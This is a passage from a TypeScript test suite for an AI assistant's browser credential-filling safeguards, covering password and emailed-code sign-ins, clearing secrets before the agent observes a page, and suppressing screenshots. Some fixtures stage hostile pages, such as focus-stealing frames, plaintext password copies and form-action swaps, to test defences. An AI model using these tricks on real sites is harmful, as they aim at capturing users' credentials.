      expect(await hasLeanSubmissionHold(page)).toBe(true);
      await page.evaluate(
        "history.pushState({}, '', '/app'); setTimeout(() => document.getElementById('sign-in').remove(), 200)",
      );
      await vi.waitFor(async () => expect(await hasLeanSubmissionHold(page)).toBe(false), 4_000);
    });

    it('does not put it back into a form the page only hid once the sign-in went through', async () => {
      const login = await saved('https://auth.example');
      await savedFill(login.id, ['username', 'password']);
      await takeControl();
      await page.evaluate(
        "document.querySelector('[name=password]').value = ''; document.getElementById('sign-in').hidden = true; history.pushState({}, '', '/app')",
      );
      await vi.waitFor(async () => expect(await hasLeanSubmissionHold(page)).toBe(false), 4_000);
      expect(await handbackErrand({ errandId, expectedEpoch: await epoch(), mode: 'continue' })).toMatchObject({
        ok: true,
      });
      expect(await takeControl()).toMatchObject({ status: 'claimed' });
      expect(await password().inputValue()).toBe('');
    });

    it('clears it again before the agent sees the page, wherever the page has moved it', async () => {
      const login = await saved('https://auth.example');
      await savedFill(login.id, ['username', 'password']);
      await takeControl();
      // A "show" control can keep a plain copy, which the handback's own sweep of password fields passes over.
      await page.evaluate(`(() => {
        const password = document.querySelector('[name=password]');
        const shown = Object.assign(document.createElement('input'), { id: 'shown', type: 'text' });
        shown.value = password.value;
        password.after(shown);
      })()`);
      expect(await page.locator('#shown').inputValue()).toBe(secret);
      expect(await handbackErrand({ errandId, expectedEpoch: await epoch(), mode: 'continue' })).toMatchObject({
        ok: true,
      });
      expect(await page.locator('#shown').inputValue()).toBe('');
      expect(await password().inputValue()).toBe('');
      expect(await hasLeanSubmissionHold(page)).toBe(false);
      await takeControl();
      expect(await password().inputValue()).toBe(secret);
    });

    it('puts it back again when a handback is refused because the page was still changing', async () => {
      const login = await saved('https://auth.example');
      await savedFill(login.id, ['username', 'password']);
      await takeControl();
      const changing = vi
        .spyOn(pageSecretHooks, 'scrubPageSecretFields')
        .mockResolvedValue({ values: [], expiry: [], clearedCount: 0, allCleared: false, retry: 'document_changed' });
      const handback = async () => handbackErrand({ errandId, expectedEpoch: await epoch(), mode: 'continue' });
      expect(await handback()).toMatchObject({ ok: false, reason: 'page_changing' });
      expect(await password().inputValue()).toBe(secret);
      changing.mockRestore();
      expect(await handback()).toMatchObject({ ok: true });
      expect(await password().inputValue()).toBe('');
    });

    it('leaves the field alone when the login changed, the principal typed, or the viewer never attached', async () => {
      const login = await saved('https://auth.example');
      await savedFill(login.id, ['username', 'password']);
      const viewer = { check: () => undefined, reservePromptOnly: () => false, attach: async () => false };
      await beginErrandTakeoverClaim({ errandId, expectedEpoch: await epoch(), viewer });
      expect(await password().inputValue()).toBe('');

      await password().fill('typed by the principal');
      expect(await resumeErrandControl({ errandId, expectedEpoch: await epoch() })).toMatchObject({ ok: true });
      expect(await password().inputValue()).toBe('typed by the principal');
      expect(await handbackErrand({ errandId, expectedEpoch: await epoch(), mode: 'continue' })).toMatchObject({
        ok: true,
      });

      await logins.store.remove(login.id, login.version);
      expect(await takeControl()).toMatchObject({ status: 'claimed' });
      expect(await password().inputValue()).toBe('');
      expect(await hasLeanSubmissionHold(page)).toBe(false);
    });
  });

  it('allows a login beside a separate checkout form', async () => {
    const item = await logins.store.create({
      site: 'auth.example',
      title: 'Login',
      username: 'principal@example.test',
      password: secret,
    });
    await page.goto('https://auth.example/u/login');
    await page.evaluate(
      `document.body.insertAdjacentHTML('beforeend', '<form id="checkout"><p>Total: $42.00</p><p>Visa ending in 4242</p><button type="submit">Place order</button></form>');`,
    );
    await savedFill(item.id, ['username', 'password']);
    expect(posts).toHaveLength(1);
    expect(Object.fromEntries(new URLSearchParams(posts[0].body))).toEqual({
      username: 'principal@example.test',
      password: secret,
    });
  });

  it('handles a control that enables after validation or stays disabled without repeated submission', async () => {
    const item = await saved('auth.example');
    await page.goto('https://auth.example/u/login');
    await page.evaluate(
      "document.querySelector('input[name=password]').addEventListener('input', () => { document.getElementById('go').disabled = true; setTimeout(() => document.getElementById('go').disabled = false, 200); });",
    );
    await savedFill(item.id, ['username', 'password']);
    expect(posts).toHaveLength(1);

    posts.length = 0;
    remaining = 2_300;
    await page.goto('https://auth.example/u/login');
    await page.evaluate(
      "document.querySelector('input[name=password]').addEventListener('input', () => { document.getElementById('go').disabled = true; });",
    );
    await expect(savedFill(item.id, ['username', 'password'])).rejects.toMatchObject({ code: 'forbidden' });
    expect(posts).toEqual([]);
    expect(await page.locator('input[name=username]').inputValue()).toBe('');
    expect(await page.locator('input[name=password]').inputValue()).toBe('');
  });

  async function binding(frame: Frame, kind: BrowserSecretField = 'password') {
    const target = await frame.locator('#chosen input').elementHandle();
    const submit = await frame.locator('#chosen button').elementHandle();
    if (!target || !submit) throw new Error('Native authentication controls missing');
    return bindBrowserSecretFields(
      page,
      [{ field: kind, target: { ref: 'e1', generation: 1, element: target, frame } as PinnedBrowserRef }],
      { ref: 'e2', generation: 1, element: submit, frame } as PinnedBrowserRef,
      new URL(frame.url()).hostname.split('.').slice(-2).join('.'),
    );
  }

  it('fills the exact cross-origin field without ambient keyboard insertion or disclosure to the focused parent', async () => {
    await page.goto('https://parent.example/login');
    const frame = page.frames().find((candidate) => candidate.url() === 'https://auth.example/login');
    if (!frame) throw new Error('Cross-origin authentication frame missing');
    const childSession = await connection.context.newCDPSession(frame);
    await childSession.detach();
    await page.locator('#untrusted').focus();
    const bound = await binding(frame);
    const nativeInsert = page.keyboard.insertText.bind(page.keyboard);
    const ambientInsert = vi.spyOn(page.keyboard, 'insertText').mockImplementation(async (value) => {
      // A regression to ambient insertion lets the page steal focus before Chrome receives the value.
      await frame.evaluate("parent.postMessage('steal-focus', 'https://parent.example')");
      await page.locator('body[data-stolen="yes"]').waitFor();
      await nativeInsert(value);
    });
    expect(await fillBoundBrowserSecrets(context(), bound, async () => [secret])).toEqual({ status: 'submitted' });
    expect(ambientInsert).not.toHaveBeenCalled();
    expect(await page.locator('body').getAttribute('data-captured')).toBeNull();
    expect(posts).toEqual([{ host: 'auth.example', body: `password=${secret}` }]);
  });

  it('fills and submits username and code fields through the same native boundary', async () => {
    for (const kind of ['username', 'code'] as const) {
      posts.length = 0;
      await page.goto('https://auth.example/login');
      await page.evaluate(
        `(() => { const field = document.querySelector('input'); field.type = 'text'; field.name = ${JSON.stringify(kind)}; field.autocomplete = ${JSON.stringify(kind === 'code' ? 'one-time-code' : 'username')}; })()`,
      );
      const bound = await binding(page.mainFrame(), kind);
      expect(await fillBoundBrowserSecrets(context(), bound, async () => [secret]), kind).toEqual({
        status: 'submitted',
      });
      expect(posts, kind).toEqual([{ host: 'auth.example', body: `${kind}=${secret}` }]);
    }
  });

  it('refuses field, form, action, readonly, disabled, and document drift after resolving without inserting or submitting', async () => {
    for (const drift of ['field', 'form', 'action', 'readonly', 'disabled', 'document'] as const) {
      await page.goto('https://auth.example/login');
      const bound = await binding(page.mainFrame());
      const filling = fillBoundBrowserSecrets(context(), bound, async () => {
        if (drift === 'document') await page.reload();
        else
          await page.evaluate(`(() => {
          const field = document.querySelector('input');
          const form = document.querySelector('form');
          const drift = ${JSON.stringify(drift)};
          if (drift === 'field') field.autocomplete = 'cc-number';
          else if (drift === 'action') form.action = '/checkout';
          else if (drift === 'readonly') field.readOnly = true;
          else if (drift === 'disabled') field.disabled = true;
          else { const replacement = form.cloneNode(false); form.replaceWith(replacement); replacement.append(...form.childNodes); }
        })()`);
        return [secret];
      });
      if (drift === 'document')
        await expect(filling, drift).rejects.toMatchObject({
          code: 'forbidden',
          message: 'The host could not safely complete this sign-in. Take a fresh observation.',
        });
      else expect(await filling, drift).toEqual({ status: 'origin_mismatch' });
      expect(await page.locator('input').inputValue(), drift).toBe('');
      expect(posts, drift).toEqual([]);
    }
  });

  it('navigates a fresh assistant page to a sign-in page and submits its native form past a hostile value setter', async () => {
    expect(page.url()).toBe('about:blank');
    const result = await executeBrowserBatch(
      context(),
      { actions: [{ kind: 'navigate', url: 'https://www.amazon.com/ap/signin' }] },
      { record: false },
    );
    expect(result).toMatchObject({ status: 'completed' });
    expect(page.url()).toBe('https://www.amazon.com/ap/signin');
    const bound = await binding(page.mainFrame());
    expect(await fillBoundBrowserSecrets(context(), bound, async () => [secret])).toEqual({ status: 'submitted' });
    await expect.poll(() => posts.length).toBe(1);
    expect(posts).toEqual([{ host: 'www.amazon.com', body: `password=${secret}` }]);
  });

  // Pins existing taint behaviour, not frame coverage: the hosting main document carries the taint
  // for every frame under it, so a cross-site frame needs no taint entry of its own.
  it('keeps screenshots refused after a secret enters a cross-site frame, until the hosting document is gone', async () => {
    await page.goto('https://parent.example/mirror');
    const frame = page.frames().find((candidate) => candidate.url() === 'https://auth.example/session');
    if (!frame) throw new Error('Cross-origin session frame missing');
    // Playwright opens a session only for a frame Chrome runs as its own out-of-process target.
    await (await connection.context.newCDPSession(frame)).detach();
    expect(await fillBoundBrowserSecrets(context(), await binding(frame), async () => [secret])).toEqual({
      status: 'cleared_after_submit',
    });
    await expect.poll(() => frame.locator('#mirror').textContent()).toBe(secret);
    const refused = await executeBrowserBatch(
      context(),
      { actions: [{ kind: 'observe', annotate: true }] },
      { record: false },
    );
    expect(refused).toMatchObject({
      status: 'completed',
      observation: { screenshot_suppressed: 'secret_document' },
    });
    expect(refused.images).toBeUndefined();
    expect(JSON.stringify(refused)).not.toContain(secret);
    // Leaving the hosting document ends its taint, together with every frame document under it.
    await executeBrowserBatch(
      context(),
      { actions: [{ kind: 'navigate', url: 'https://parent.example/login' }] },
      { record: false },
    );
    expect(
      await executeBrowserBatch(context(), { actions: [{ kind: 'observe', annotate: true }] }, { record: false }),
    ).toMatchObject({ status: 'completed', images: [{ mime_type: 'image/jpeg' }] });
  });

  it('loads nothing speculatively, so every page is a request the document gate decides', async () => {
    await executeBrowserBatch(
      context(),
      { actions: [{ kind: 'navigate', url: 'https://parent.example/help/speculate' }] },
      { record: false },
    );
    await page.waitForTimeout(500);
    expect(parentDocuments).toEqual(['/help/speculate']);
  });
  describe("signing in with a code from the assistant's own mail", () => {
    beforeEach(async () => {
      await runMigrations(await initTestDb());
      await recordWebAlias(ALIAS);
      await createAgentGroup({
        id: 'external-email',
        name: 'external-email',
        folder: 'external-email',
        agent_provider: null,
        created_at: new Date().toISOString(),
      });
      const mailSeedAt = new Date().toISOString();
      await createAgentGroup({
        id: 'main',
        name: 'Main',
        folder: 'main',
        agent_provider: null,
        created_at: mailSeedAt,
      });
      await getDb().run(
        `INSERT OR REPLACE INTO gws_ea_browser_errands
         (id, thread_id, source_agent_group_id, title, goal, identity_context, mandate_json, created_at, updated_at)
         VALUES ('native-fill-job', 'system:browser:native-fill-job', 'main', 'Assistant mail sign-in', 'Sign in with code', 'assistant', '{"spend":{"mode":"confirm_all"},"effects":["navigate","fill","choose","submit_unpaid"]}', ?, ?)`,
        mailSeedAt,
        mailSeedAt,
      );
      await getDb().run(
        'UPDATE gws_ea_profile SET external_email_agent_group_id = ?, assistant_workspace_email = ? WHERE singleton = 1',
        'external-email',
        'assistant@example.test',
      );
      setActiveInbox({
        gmailAddress: async () => 'assistant@example.test',
        knownGmailAddress: () => 'assistant@example.test',
        wakeSignIn: () => undefined,
      } as unknown as InboxRuntime);
    });
    afterEach(() => {
      setActiveInbox(undefined);
    });

    /** The site's email reaches the assistant inbox, and the isolated interpreter answers its claim. */
    async function deliver(value: string): Promise<void> {
      const mail = parseGmailMessage({
        id: 'sign-in-code',
        threadId: 'sign-in-code',
        labelIds: ['INBOX'],
        internalDate: String(Date.now()),
        payload: {
          mimeType: 'text/plain',
          headers: [
            { name: 'Authentication-Results', value: 'mx.google.com; dkim=pass header.d=auth.example' },
            { name: 'From', value: 'login@auth.example' },
            { name: 'To', value: ALIAS },
            { name: 'Subject', value: 'Your sign-in code' },
          ],
          body: { data: Buffer.from(`Your code is ${value}`).toString('base64url') },
        },
      });
      expect(await routeSignInMail(mail, new Date())).toBe(true);
      const [interpreter] = await getSessionsByAgentGroup('external-email');
      expect(await answerSignInReply({ kind: 'code', value }, interpreter)).toEqual({ status: 'accepted' });
    }

    it('fills the alias, lets the agent press Send code, then fills the emailed code and submits it', async () => {
      await page.goto('https://auth.example/code-login');
      expect(await executeSignInCode(context(), await refsFor({ email_field: 'Email' }))).toEqual({
        status: 'filled',
      });
      const { send } = await refsFor({ send: 'Send code' });
      const judgeSpy = vi.spyOn(judgeModule, 'verifyBrowserActionAlignment').mockImplementationOnce(async (input) => {
        const errand = (await input.coordinator.getErrand(input.errandId))!;
        return {
          status: 'allow',
          layer: 'layer2_verified',
          errand,
          mandate: parseErrandMandate(errand.mandate_json),
        };
      });
      try {
        expect(
          await executeBrowserBatch(context(), { actions: [{ kind: 'click', ...send }] }, { record: false }),
        ).toMatchObject({ status: 'completed' });
      } finally {
        judgeSpy.mockRestore();
      }
      await expect.poll(() => page.locator('h1').textContent()).toBe('Check your email');
      await deliver('482913');
      // The code waits for a step that names its field.
      expect(await executeSignInCode(context(), {})).toEqual({ status: 'code_field_needed' });
      const result = await executeSignInCode(context(), await refsFor({ code_field: 'Code', submit: 'Verify' }));
      expect(result).toEqual({ status: 'code_filled' });
      expect(posts.map((post) => Object.fromEntries(new URLSearchParams(post.body)))).toEqual([
        { email: ALIAS },
        { code: '482913' },
      ]);
      await expect.poll(() => page.locator('h1').textContent()).toBe('Signed in');
      expect(JSON.stringify({ result, observation: await observePage(page) })).not.toContain('482913');
    });

    it('answers origin_mismatch for a code field on another site, keeping the code', async () => {
      await page.goto('https://auth.example/code-login');
      await executeSignInCode(context(), await refsFor({ email_field: 'Email' }));
      await deliver('482913');
      await executeBrowserBatch(
        context(),
        { actions: [{ kind: 'navigate', url: 'https://parent.example/elsewhere' }] },
        { record: false },
      );
      await page.setContent(
        '<form method="post" action="/verify"><label>Code<input name="code"></label><button type="submit">Verify</button></form>',
      );
      expect(await executeSignInCode(context(), await refsFor({ code_field: 'Code', submit: 'Verify' }))).toEqual({
        status: 'origin_mismatch',
      });
      expect(posts).toEqual([]);
      // The refusal spends nothing: the same code still completes on the claimed site.
      await executeBrowserBatch(
        context(),
        { actions: [{ kind: 'navigate', url: 'https://auth.example/code-login' }] },
        { record: false },
      );
      await page.setContent(
        '<form method="post" action="/code/verify"><label>Code<input name="code"></label><button type="submit">Verify</button></form>',
      );
      expect(await executeSignInCode(context(), await refsFor({ code_field: 'Code', submit: 'Verify' }))).toEqual({
        status: 'code_filled',
      });
      expect(posts).toEqual([{ host: 'auth.example', body: 'code=482913' }]);
    });
  });
});

describe('executeFillSecret and readVaultSiteInfo safeguards', () => {
  let unitRoot: string;
  let storeFixture: ReturnType<typeof testLoginStore>;

  beforeEach(async () => {
    unitRoot = await mkdtemp(join(tmpdir(), 'browser-fill-unit-'));
    await runMigrations(await initTestDb());
    await recordWebAlias(ALIAS);
    storeFixture = testLoginStore(join(unitRoot, 'browser'));
    vi.spyOn(loginStores, 'getLoginStore').mockResolvedValue(storeFixture.store);
  });

  afterEach(async () => {
    vi.restoreAllMocks();
    await closeDb();
    await rm(unitRoot, { recursive: true, force: true });
  });

  it('redacts another profile username without exposing its vault handle in readVaultSiteInfo', async () => {
    const assistant = await storeFixture.store.create({
      site: 'shop.example',
      title: 'Assistant login',
      username: ALIAS,
      password: secret,
    });
    const principal = await storeFixture.store.create({
      site: 'shop.example',
      title: 'Principal login',
      username: 'principal@example.test',
      password: secret,
    });

    const assistantView = await readVaultSiteInfo(['https://shop.example'], async () => undefined, 'assistant');
    expect(assistantView.info.vault_items).toEqual([
      { item_handle: assistant.id, title: 'Assistant login', account: 'assistant' },
    ]);
    expect(assistantView.accounts).toEqual(
      expect.arrayContaining([
        { name: ALIAS, label: `[the assistant's saved username (${assistant.id})]` },
        { name: 'principal@example.test', label: '[saved account username]' },
      ]),
    );
    expect(JSON.stringify(assistantView)).not.toContain(principal.id);

    const principalView = await readVaultSiteInfo(['https://shop.example'], async () => undefined, 'principal');
    expect(principalView.info.vault_items).toEqual([
      { item_handle: principal.id, title: 'Principal login', account: 'principal' },
    ]);
    expect(principalView.accounts).toEqual(
      expect.arrayContaining([
        { name: 'principal@example.test', label: `[the principal's saved username (${principal.id})]` },
        { name: ALIAS, label: '[saved account username]' },
      ]),
    );
    expect(JSON.stringify(principalView)).not.toContain(assistant.id);
  });

  it('returns site_busy from executeFillSecret when initial withCredentialPageGuard lease acquisition is refused', async () => {
    const at = new Date().toISOString();
    await createAgentGroup({
      id: 'main',
      name: 'Main',
      folder: 'main',
      agent_provider: null,
      created_at: at,
    });
    await getDb().run(
      `INSERT INTO gws_ea_browser_errands
       (id, thread_id, source_agent_group_id, title, goal, identity_context, mandate_json, created_at, updated_at)
       VALUES ('errand-fill-busy', 'thread-fill-busy', 'main', 'Fill', 'Sign in', 'principal', '{}', ?, ?)`,
      at,
      at,
    );
    await new SiteLeaseStore(getDb()).acquire('other-principal-job', 'https://auth.example/', 'principal');

    const cdp = {
      once: () => undefined,
      on: vi.fn(),
      detach: async () => undefined,
      send: vi.fn(async () => ({
        frameTree: { frame: { id: 'target-busy', loaderId: 'loader-1' } },
        targetInfo: { targetId: 'target-busy' },
      })),
    };
    const gate = { on: vi.fn(), send: vi.fn(async () => undefined) };
    const fakePage = {
      url: () => 'https://auth.example/login',
      isClosed: () => false,
      on: vi.fn(),
      off: vi.fn(),
      once: vi.fn(),
      frames: () => [],
      mainFrame: () => ({ url: () => 'https://auth.example/login' }),
      context: () => ({
        newCDPSession: async () => cdp,
        browser: () => ({ once: () => undefined, newBrowserCDPSession: async () => gate }),
      }),
    } as unknown as Page;
    const ctx = {
      job: { id: 'errand-fill-busy' },
      request: { id: 'req-busy' },
      store: { db: getDb() },
      runtime: {},
      page: async () => fakePage,
      signal: new AbortController().signal,
      remaining: () => 10_000,
      assertActive: async () => undefined,
      wakeWaiters: vi.fn(async () => undefined),
    } as unknown as BrowserExecutionContext;

    const result = await executeFillSecret(ctx, {
      item_handle: 'vault_1',
      username: { ref: 'e1', generation: 1 },
    });
    expect(result).toEqual({ status: 'site_busy' });
  });
});
